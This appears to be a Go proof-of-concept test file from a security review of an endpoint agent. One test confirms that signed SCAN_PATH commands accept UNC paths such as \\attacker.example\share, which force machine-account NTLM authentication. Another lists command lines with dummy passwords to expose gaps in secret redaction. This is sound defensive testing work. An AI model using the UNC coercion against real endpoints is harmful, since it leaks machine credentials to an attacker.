// PoC (security review 2026-12-10, findings SR-04 and SR-10). NOT part of the
// build. Copy into internal/command/ of a TEMPORARY copy of the agent tree:
//   go test -run 'TestPoC' ./internal/command/
package command

import (
	"crypto/ed25519"
	"crypto/rand"
	"testing"
	"time"

	"github.com/securityiq/agent/internal/events"
	"github.com/securityiq/agent/internal/sigkey"
)

// SR-04: SCAN_PATH needs no approval and accepts UNC and device paths, so an
// operator with agent_command:issue can make any Windows endpoint open
// \\attacker\share as LocalSystem (machine-account NTLM authentication).
func TestPoCUNCPathsPassVerifier(t *testing.T) {
	pub, priv, _ := ed25519.GenerateKey(rand.Reader)
	v := Verifier{DeviceID: "DEV-1", ServerKey: sigkey.FromEd25519(pub)}
	for _, p := range []string{`\\attacker.example\share`, `\\?\UNC\attacker.example\share\x`, `\\.\pipe\x`, `C:\Users\x\..`} {
		now := time.Now()
		c := Command{ID: "id-" + p, Type: ScanPath, DeviceID: "DEV-1", Params: map[string]string{"path": p},
			IssuedAt: now, ExpiresAt: now.Add(time.Minute)}
		c.Signature = ed25519.Sign(priv, c.SigningBytes())
		if err := v.Verify(c); err != nil {
			t.Errorf("%s rejected: %v", p, err)
			continue
		}
		t.Logf("CONFIRMED: SCAN_PATH %s passes Verifier with no approval_ref", p)
	}
}

// SR-10: command-line redaction misses common secret forms.
func TestPoCRedactionGaps(t *testing.T) {
	for _, s := range []string{
		`mysql -u root -pS3cretPass db`,
		`curl -u admin:S3cretPass https://x`,
		`curl -H "Authorization: Bearer eyJhbGciOi.S3cret" https://x`,
		`net use \\srv\c$ S3cretPass /user:corp\admin`,
		`psql postgresql://app:S3cretPass@db/app`,
		`sshpass -p S3cretPass ssh host`,
		`cmdkey /add:srv /user:admin /pass:S3cretPass`,
		`schtasks /create /ru admin /rp S3cretPass /tn x /tr y`,
		`az login --service-principal -u id -p S3cretPass`,
	} {
		out := events.RedactCommandLine(s)
		if out == s || containsSecret(out) {
			t.Logf("CONFIRMED gap: %q -> %q", s, out)
		}
	}
}

func containsSecret(s string) bool {
	for i := 0; i+10 <= len(s); i++ {
		if s[i:i+10] == "S3cretPass" {
			return true
		}
	}
	return false
}
